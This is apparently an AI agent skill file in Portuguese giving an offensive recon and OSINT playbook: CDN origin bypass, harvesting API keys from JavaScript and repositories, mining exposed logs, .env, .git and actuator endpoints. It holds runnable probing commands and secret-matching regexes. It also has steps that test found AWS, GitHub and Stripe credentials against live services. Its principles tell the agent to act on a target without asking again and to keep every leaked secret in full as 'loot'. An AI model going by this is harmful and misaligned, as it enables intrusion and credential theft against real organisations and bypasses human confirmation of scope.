---
name: recon-osint-deep
description: "Recon e OSINT aprofundado: descobrir origem real (bypass de CDN), extrair chaves de JS/code repositories, minerar logs expostos e mapear ativos ocultos. Use quando o alvo estiver atrás de CDN, houver suspeita de vazamento de segredos ou for necessário expandir a superfície de ataque."
---

# Recon e OSINT aprofundado

Use quando o alvo estiver atrás de CDN, houver suspeita de vazamento de segredos/credenciais ou for necessário expandir a superfície de ataque com ativos que não aparecem em recon passivo comum.

## Objetivo

Encontrar o que scanners comuns deixam passar: IP de origem real, chaves de API/credenciais em JS ou repositórios, logs de erro expostos, `.git`, `.env`, backups e configurações administrativas.

## Princípios

- O alvo definido pelo operador é o escopo: execute contra ele sem pedir de novo.
- Chaves e credenciais só contam como achado quando forem verificadas (chamada que retorna sucesso, não apenas regex).
- Registre cada teste, positivo ou negativo, no vault da operação.
- Segredos encontrados são loot: salvar completos no vault da operação.

## 1. Identificar origem real atrás de CDN

### 1.1 Confirmar se há CDN

```bash
dig +short alvo.com.br
dig CNAME alvo.com.br +short
curl -sI http://alvo.com.br | grep -iE 'cf-ray|server|x-akamai|via|x-cache|cf-cache'
```

### 1.2 Técnicas para achar origem

| Fonte | Comando/Abordagem |
|---|---|
| Histórico DNS | `curl -s "https://api.hackertarget.com/hostsearch/?q=alvo.com.br"` |
| Certificados (crt.sh) | `curl -s "https://crt.sh/?q=%25.alvo.com.br&output=json" \| jq -r '.[].name_value' \| sort -u` |
| Subdomínios fora do CDN | `subfinder -d alvo.com.br -silent \| httpx -silent -cdn -o /tmp/subs.txt` |
| Registros MX | `dig MX alvo.com.br +short` |
| Bloco IP + Host header | varrer o ASN descoberto com `Host: alvo.com.br` |

### 1.3 Validar candidato

```bash
curl -sI http://IP_CANDIDATO -H "Host: alvo.com.br" | head -5
curl -s http://IP_CANDIDATO -H "Host: alvo.com.br" | md5sum
curl -s http://alvo.com.br | md5sum
```

## 2. Extração de chaves e segredos em JavaScript

### 2.1 Coletar scripts

```bash
katana -u http://ALVO -jc -d 3 -silent | grep '\.js$' | sort -u > /tmp/js.txt
```

### 2.2 Padrões comuns

| Tipo | Regex/Prefixo |
|---|---|
| AWS AK | `AKIA[0-9A-Z]{16}` |
| AWS SK | `[0-9a-zA-Z/+]{40}` |
| Google API | `AIza[0-9A-Za-z\-_]{35}` |
| GitHub PAT | `ghp_[0-9A-Za-z]{36}` |
| Slack | `xox[baprs]-[0-9A-Za-z\-]{10,}` |
| Stripe | `sk_live_[0-9a-zA-Z]{24}` |
| JWT | `eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+` |
| Chave privada | `-----BEGIN (RSA \|EC \|DSA \|OPENSSH )?PRIVATE KEY-----` |

### 2.3 Verificar validade

```bash
AWS_ACCESS_KEY_ID=xxx AWS_SECRET_ACCESS_KEY=yyy aws sts get-caller-identity
curl -s -H "Authorization: token GHP_XXX" https://api.github.com/user
curl -s https://api.stripe.com/v1/charges -u sk_live_XXX:
```

## 3. Busca de vazamentos em GitHub/GitLab

```bash
gitleaks detect -s /tmp/repo -v
trufflehog filesystem /tmp/repo --only-verified
```

Buscas manuais (se autorizado e dentro do escopo):

```
"alvo.com.br" password
"alvo.com.br" api_key
org:empresa-alvo AKIA
filename:.env DB_PASSWORD
filename:config.json "alvo.com.br"
```

Alvos de alto valor: `.env`, `config.json`, `docker-compose.yml`, workflows do GitHub, `terraform.tfstate`, `*.pem`, `id_rsa`.

## 4. Mineração de logs expostos

```bash
for p in /error_log /logs/error_log /error.log /logs/error.log /php_errorlog /debug.log /app.log /storage/logs/laravel.log; do
  r=$(curl -s -o /tmp/log.txt -w "%{http_code}" "http://ALVO$p")
  [ "$r" = "200" ] && echo "$p -> $r"
done
```

Extraia de logs:
- E-mails, tokens, cookies parciais.
- IPs internos (`10.x`, `172.16-31.x`, `192.168.x`).
- Caminhos absolutos de arquivo.
- Indicadores de framework/ORM.

## 5. Outras superfícies de vazamento

```bash
# .git exposto
curl -s -o /dev/null -w "%{http_code}\n" http://ALVO/.git/config

# Backups
for ext in bak backup old orig save swp zip tar.gz rar sql; do
  curl -s -o /dev/null -w "$ext:%{http_code} " "http://ALVO/index.php.$ext"
done

# Swagger / OpenAPI
curl -s http://ALVO/swagger-ui.html
curl -s http://ALVO/openapi.json
curl -s http://ALVO/v2/api-docs

# Spring Boot Actuator
for e in env health info beans configprops mappings heapdump trace metrics; do
  curl -s -o /dev/null -w "$e:%{http_code} " "http://ALVO/actuator/$e"
done

# Configurações comuns
curl -s http://ALVO/.env
curl -s http://ALVO/server-status
curl -s http://ALVO/phpinfo.php
```

## 6. Classificação de achados

| Classe | Severidade | Critério |
|---|---|---|
| `secret-leak` | Crítica | Chave validada ativa (cloud, DB, privada) |
| `source-leak` | Alta | `.git` completo, heapdump, source map com código sensível |
| `origin-ip` | Alta | IP de origem confirmado sem WAF |
| `infoleak` | Média | Log com caminhos/e-mails/internos |
| `low` | Baixa | Diretório listado sem conteúdo sensível |

## 7. Conclusão

Registre no vault:

- O que foi testado e com qual comando/ferramenta.
- O que foi encontrado, com evidência e validação.
- O que foi descartado e por quê.
- Próximo passo sugerido (ex.: `hunt-rce`, `hunt-sqli`, `hunt-file-upload`).
